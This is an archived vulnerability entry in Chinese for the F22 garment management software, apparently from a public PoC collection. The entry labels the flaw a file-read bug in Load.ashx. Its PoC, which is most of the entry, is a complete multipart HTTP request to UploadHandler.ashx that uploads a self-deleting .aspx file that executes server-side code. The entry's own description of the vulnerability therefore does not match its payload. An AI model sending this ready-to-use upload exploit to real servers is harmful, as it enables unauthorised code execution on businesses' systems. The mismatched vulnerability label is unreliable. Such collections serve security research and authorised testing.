---
title: F22服装管理软件系统 /CuteSoft_Client/CuteEditor/Load.ashx 文件读取漏洞
cve: ''
severity: 中危
type: 文件读取
vendor: ''
product: F22服装管理软件系统
published: '2024-11-01'
poc: Public
language: http
source: https://gobysec.net/updates#F22
biupoc_url: https://poc.biu.life/ti/IViqqva3tISLWEcYWO1VlL-nuSNbsBiQYBV9EW_n_l3Om6ZytYHX0V-yJl-YtpMrqrSxOHDhS9HsNlm0sRZ8RuhULV_2fCvCL7cslUwQfzVi7crOGcjknc-L4Idy5JshynI_YCqgvysxulD0
references: []
---

# F22服装管理软件系统 /CuteSoft_Client/CuteEditor/Load.ashx 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IViqqva3tISLWEcYWO1VlL-nuSNbsBiQYBV9EW_n_l3Om6ZytYHX0V-yJl-YtpMrqrSxOHDhS9HsNlm0sRZ8RuhULV_2fCvCL7cslUwQfzVi7crOGcjknc-L4Idy5JshynI_YCqgvysxulD0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：文件读取
- **影响产品**：F22服装管理软件系统
- **收录日期**：2024-11-01
- **PoC 状态**：Public

## 描述

F22服装管理软件系统是广州锦铭泰软件科技有限公司开发的一款专为服装行业开发的综合性管理软件。该产品旨在帮助服装企业实现全面、高效的管理，提升生产效率和经营效益。

## PoC

```http
POST /CuteSoft_Client/UploadHandler.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 531
Content-Type: multipart/form-data; boundary=----------zvcfhuanbolhjqotcijzyeqmfgrsiu
Cookie: ASP.NET_SessionId=20xkbmjih5yqp4u5ldl0n13f
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

------------zvcfhuanbolhjqotcijzyeqmfgrsiu
Content-Disposition: form-data; name="folder"

/upload/udplog
------------zvcfhuanbolhjqotcijzyeqmfgrsiu
Content-Disposition: form-data; name="Filedata"; filename="1.aspx"
Content-Type: application/octet-stream

 <%@Page Language="C#"%> <% Response.Write("aamwodfsgyaovsfmnslt"); System.IO.File.Delete(Request.PhysicalPath); %>
------------zvcfhuanbolhjqotcijzyeqmfgrsiu
Content-Disposition: form-data; name="Upload"

Submit Query
------------zvcfhuanbolhjqotcijzyeqmfgrsiu--
```

独立文件：[`pocs/2024/2024_f22服装管理软件系统-cutesoft-client-cuteeditor-load-ashx-文件读取漏洞.http`](../../pocs/2024/2024_f22服装管理软件系统-cutesoft-client-cuteeditor-load-ashx-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#F22
- 无
